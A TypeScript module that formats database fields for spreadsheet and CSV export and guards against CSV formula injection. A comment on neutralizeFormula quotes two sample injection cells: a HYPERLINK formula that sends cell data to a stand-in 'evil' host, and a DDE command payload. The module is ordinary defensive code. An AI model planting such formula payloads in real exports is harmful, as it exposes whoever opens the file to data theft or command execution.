import { e164ToLocal, tr, type FieldDef, type Lang, type M2O } from '@ecms/shared';
import { relationTarget } from '../query/fields.js';
import { boolLabel, selectionLabel } from '../query/labels.js';
import type { ModelBinding } from '../model-registry.js';

/** Spreadsheet cell value (exceljs accepts these as-is). */
export type CellValue = string | number | boolean | Date | null;

export interface ExportColumn {
  key: string;
  header: string;
  f: FieldDef;
  width: number;
  numFmt?: string;
  /** many2one in keys mode: target column used as the import key (e.g. code), read via a subquery. */
  keyColumn?: string;
  cell(value: unknown, keyValue: unknown): CellValue;
}

const MONEY_FMT: Record<Lang, string> = { ar: '#,##0 "ج.م"', en: '#,##0 "EGP"' };
const DATE_FMT = 'dd/mm/yyyy';
const DATETIME_FMT = 'dd/mm/yyyy hh:mm';
const TAG_SEP = '، ';

const cairoParts = new Intl.DateTimeFormat('en-CA', {
  timeZone: 'Africa/Cairo', year: 'numeric', month: '2-digit', day: '2-digit', hour: '2-digit', minute: '2-digit', second: '2-digit', hourCycle: 'h23',
});

/** 'YYYY-MM-DD' → Date at UTC midnight (Excel stores dates without zone). */
export function excelDate(ymd: unknown): Date | null {
  if (typeof ymd !== 'string' || !/^\d{4}-\d{2}-\d{2}/.test(ymd)) return null;
  const [y, m, d] = ymd.slice(0, 10).split('-').map(Number) as [number, number, number];
  return new Date(Date.UTC(y, m - 1, d));
}

/** Timestamp → Date whose UTC fields equal the Africa/Cairo wall clock (what Excel will display). */
export function excelCairoDateTime(v: unknown): Date | null {
  const d = v instanceof Date ? v : typeof v === 'string' ? new Date(v) : null;
  if (!d || Number.isNaN(d.getTime())) return null;
  const p = Object.fromEntries(cairoParts.formatToParts(d).map((x) => [x.type, x.value])) as Record<string, string>;
  return new Date(Date.UTC(Number(p['year']), Number(p['month']) - 1, Number(p['day']), Number(p['hour']), Number(p['minute']), Number(p['second'])));
}

function widthFor(f: FieldDef, header: string): number {
  const base: Partial<Record<FieldDef['type'], number>> = {
    date: 12, datetime: 17, money: 14, decimal: 12, int: 10, bool: 8, phone: 15, nid: 17, time: 8, text: 40, json: 30,
  };
  return Math.max(base[f.type] ?? 22, Math.min(header.length + 4, 40));
}

/** Column spec per exported field: header in the request language (or field key in keys mode) + cell formatting. */
export function exportColumns(b: ModelBinding, keys: string[], lang: Lang, keysMode: boolean): ExportColumn[] {
  return keys.map((key) => {
    const f = b.meta.fields[key]!;
    const header = keysMode ? key : tr(f.label, lang);
    const col: ExportColumn = { key, header, f, width: widthFor(f, header), cell: (v) => plainCell(v) };
    switch (f.type) {
      case 'date':
        Object.assign(col, { numFmt: DATE_FMT, cell: (v: unknown) => excelDate(v) });
        break;
      case 'datetime':
        Object.assign(col, { numFmt: DATETIME_FMT, cell: (v: unknown) => excelCairoDateTime(v) });
        break;
      case 'money':
        Object.assign(col, { numFmt: MONEY_FMT[lang], cell: numberCell });
        break;
      case 'decimal':
        Object.assign(col, { numFmt: '#,##0.##', cell: numberCell });
        break;
      case 'int':
        col.cell = numberCell;
        break;
      case 'phone':
        Object.assign(col, { numFmt: '@', cell: (v: unknown) => (typeof v === 'string' && v ? e164ToLocal(v) : null) });
        break;
      case 'nid':
        Object.assign(col, { numFmt: '@' });
        break;
      case 'selection':
        col.cell = (v) => (v === null || v === undefined ? null : keysMode ? String(v) : selectionLabel(f, v, lang));
        break;
      case 'bool':
        col.cell = (v) => (v === null || v === undefined ? null : keysMode ? Boolean(v) : boolLabel(v, lang));
        break;
      case 'tags':
        col.cell = (v) => (Array.isArray(v) && v.length ? v.join(TAG_SEP) : null);
        break;
      case 'json':
        col.cell = (v) => (v === null || v === undefined ? null : JSON.stringify(v));
        break;
      case 'many2one': {
        const importKey = f.relation?.importKeys[0];
        if (keysMode) col.keyColumn = importKey && relationTarget(b, key).target.allColumns[importKey] ? importKey : 'id';
        col.cell = (v, keyValue) => m2oCell(v as M2O | null, keyValue, keysMode);
        break;
      }
      default:
        break;
    }
    return col;
  });
}

function plainCell(v: unknown): CellValue {
  if (v === null || v === undefined) return null;
  if (v instanceof Date) return v;
  if (typeof v === 'number' || typeof v === 'boolean') return v;
  return String(v);
}

function numberCell(v: unknown): CellValue {
  if (v === null || v === undefined || v === '') return null;
  const n = Number(v);
  return Number.isFinite(n) ? n : null;
}

function m2oCell(v: M2O | null, keyValue: unknown, keysMode: boolean): CellValue {
  if (!v) return null;
  if (keysMode) return keyValue === null || keyValue === undefined ? v.id : (typeof keyValue === 'number' ? keyValue : String(keyValue));
  return v.display;
}

/** A plain number as people write it (a phone `+20 10 1234 5678`, an amount `-150.50`): never a formula. */
const PLAIN_NUMBER_RE = /^[+-]?[\d .,()]*\d[\d .,()]*$/;

/**
 * A text cell a spreadsheet would read as a formula (CSV / formula injection, CWE-1236): one starting with `=`, `@`, a
 * tab or a CR, or with `+` / `-` unless it is a plain number. Exports carry text typed by anyone — the website's
 * inquiries, the marketing site's leads — and a cell such as `=HYPERLINK("https://evil/?"&A2)` or `+cmd|' /C calc'!A0`
 * would run when the front desk opens the CSV. Such a cell gets a leading `'`: the spreadsheet shows it as text.
 */
export function neutralizeFormula(s: string): string {
  if (!s) return s;
  const c = s[0]!;
  if (c === '=' || c === '@' || c === '\t' || c === '\r') return `'${s}`;
  if ((c === '+' || c === '-') && !PLAIN_NUMBER_RE.test(s)) return `'${s}`;
  return s;
}

/** CSV text of a cell (dates dd/mm/yyyy like the sheet; text never read as a formula). */
export function csvText(col: ExportColumn, value: CellValue): string {
  if (value === null) return '';
  if (value instanceof Date) {
    const p = (n: number) => String(n).padStart(2, '0');
    const date = `${p(value.getUTCDate())}/${p(value.getUTCMonth() + 1)}/${value.getUTCFullYear()}`;
    return col.f.type === 'datetime' ? `${date} ${p(value.getUTCHours())}:${p(value.getUTCMinutes())}` : date;
  }
  return typeof value === 'string' ? neutralizeFormula(value) : String(value);
}

export function csvEscape(s: string): string {
  return /[",\r\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
}
